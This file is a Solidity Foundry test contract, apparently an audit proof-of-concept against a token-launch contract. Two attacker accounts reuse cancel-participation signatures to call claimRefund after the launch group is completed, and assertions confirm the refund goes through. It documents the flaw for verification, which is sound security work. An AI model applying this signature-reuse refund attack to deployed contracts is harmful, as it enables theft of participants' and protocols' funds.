// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_254_L11b1_r2 is ExhibitHarness {
    address private attacker;
    uint256 private attackerPk;
    address private attacker2;
    uint256 private attacker2Pk;
    bytes32 private constant USER_ID = keccak256("attacker");
    bytes32 private constant USER_ID2 = keccak256("attacker2");
    bytes32 private constant PART_ID = keccak256("part1");
    bytes32 private constant PART_ID2 = keccak256("part2");
    uint256 private constant TOKEN_AMOUNT = 1000e18;

    function exploit() internal override {
        attackerPk = 0xA11CE;
        attacker = vm.addr(attackerPk);
        attacker2Pk = 0xB0B;
        attacker2 = vm.addr(attacker2Pk);

        _attacker(attacker);
        _attacker(attacker2);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        vm.startPrank(admin.addr);
        currency.transfer(attacker, 2000e18);
        currency.transfer(attacker2, 2000e18);
        vm.stopPrank();

        _setupLaunchGroup();
        _participate(attacker, USER_ID, PART_ID);
        _participate(attacker2, USER_ID2, PART_ID2);
        bytes memory cancelSig = _signCancel(attacker, USER_ID, PART_ID);
        bytes memory cancelSig2 = _signCancel(attacker2, USER_ID2, PART_ID2);
        _completeGroup();
        _attack(attacker, USER_ID, PART_ID, cancelSig);
        _attack(attacker2, USER_ID2, PART_ID2, cancelSig2);
    }

    function _participate(address user, bytes32 userId, bytes32 partId) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: TOKEN_AMOUNT,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        currency.approve(
            address(launch),
            _getCurrencyAmount(testLaunchGroupId, address(currency), TOKEN_AMOUNT)
        );
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _signCancel(address user, bytes32 userId, bytes32 partId) private view returns (bytes memory) {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        return _signRequest(abi.encode(req));
    }

    function _completeGroup() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _attack(address user, bytes32 userId, bytes32 partId, bytes memory cancelSig) private {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });

        uint256 balBefore = currency.balanceOf(user);
        bytes memory data = abi.encodeWithSelector(launch.claimRefund.selector, req, cancelSig);

        vm.prank(user);
        bool ok = _bypass("claimRefund with cancel signature", address(launch), data);
        assertTrue(ok, "bypass failed");

        uint256 refund = _getCurrencyAmount(testLaunchGroupId, address(currency), TOKEN_AMOUNT);
        assertEq(currency.balanceOf(user), balBefore + refund, "no refund");
    }
}

